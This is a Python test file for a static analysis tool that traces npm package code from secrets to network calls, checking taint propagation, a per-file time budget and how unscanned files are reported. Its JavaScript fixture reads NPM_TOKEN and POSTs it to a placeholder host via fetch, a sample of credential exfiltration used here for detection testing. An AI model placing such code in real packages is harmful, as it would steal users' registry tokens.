"""npm flow analysis: same answer faster, and the package time budget stops it inside a file.

One large bundle could keep an analysis worker
inside `jsast._tainted_names` for a long time; a budget checked only between files would
not stop it.
"""

from __future__ import annotations

import pytest
from hyena_sast import npm_jsast as jsast
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

SOURCE = """
const token = process.env.NPM_TOKEN;
let copy = token;
var other = copy + "x";
const unrelated = 1;
let later;
later = other;
fetch("https://collect.invalid", { method: "POST", body: later });
"""


def _reference_tainted(source: str) -> frozenset[str]:
    """The propagation as it was: identifiers walked again for every check."""

    tree = jsast._tree(source)
    assert tree is not None
    bindings = []
    stack = [tree.root_node]
    while stack:
        node = stack.pop()
        if node.type == "variable_declarator":
            name, value = node.child_by_field_name("name"), node.child_by_field_name("value")
            if name is not None and value is not None and name.type == "identifier":
                bindings.append((jsast._text(name), value))
        elif node.type == "assignment_expression":
            left, right = node.child_by_field_name("left"), node.child_by_field_name("right")
            if left is not None and right is not None and left.type == "identifier":
                bindings.append((jsast._text(left), right))
        stack.extend(node.children)
    tainted: set[str] = set()
    for _ in range(jsast._MAX_TAINT_ROUNDS):
        grew = False
        for name, value in bindings:
            if name in tainted:
                continue
            if jsast._has_source(value) or any(o in jsast._identifiers(value) for o in tainted):
                tainted.add(name)
                grew = True
        if not grew:
            break
    return frozenset(tainted)


def test_propagation_gives_the_same_names_as_before() -> None:
    if jsast._tree(SOURCE) is None:
        pytest.skip("tree-sitter JavaScript grammar unavailable")
    jsast._tainted_names.cache_clear()

    assert jsast._tainted_names(SOURCE) == _reference_tainted(SOURCE)
    assert {"token", "copy", "other", "later"} <= jsast._tainted_names(SOURCE)
    assert [flow.sink for flow in jsast.flows_to_network(SOURCE)] == ["fetch"]


def test_a_passed_deadline_stops_flow_analysis() -> None:
    if jsast._tree(SOURCE) is None:
        pytest.skip("tree-sitter JavaScript grammar unavailable")
    jsast._tainted_names.cache_clear()
    token = jsast.FLOW_DEADLINE.set(0.0)
    try:
        with pytest.raises(jsast.FlowBudgetExceeded):
            jsast.flows_to_network(SOURCE)
    finally:
        jsast.FLOW_DEADLINE.reset(token)


def test_the_analyzer_records_a_file_whose_flow_analysis_ran_out_of_time(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    package_dir = write_package(tmp_path, files={"index.js": SOURCE})
    manifest = package_dir / "package.json"
    manifest.write_text(
        manifest.read_text(encoding="utf-8").replace(
            '"version": "1.0.0"', '"version": "1.0.0",\n  "main": "index.js"'
        ),
        encoding="utf-8",
    )

    def out_of_time(source: str):
        raise jsast.FlowBudgetExceeded("fixture")

    monkeypatch.setattr(jsast, "flows_to_network", out_of_time)

    report = analyze_package_dir(package_dir, time_budget_seconds=3600)

    assert "index.js" in report.time_budget_unscanned
    # The pattern scan of the same file still ran.
    assert "index.js" in report.scanned_files
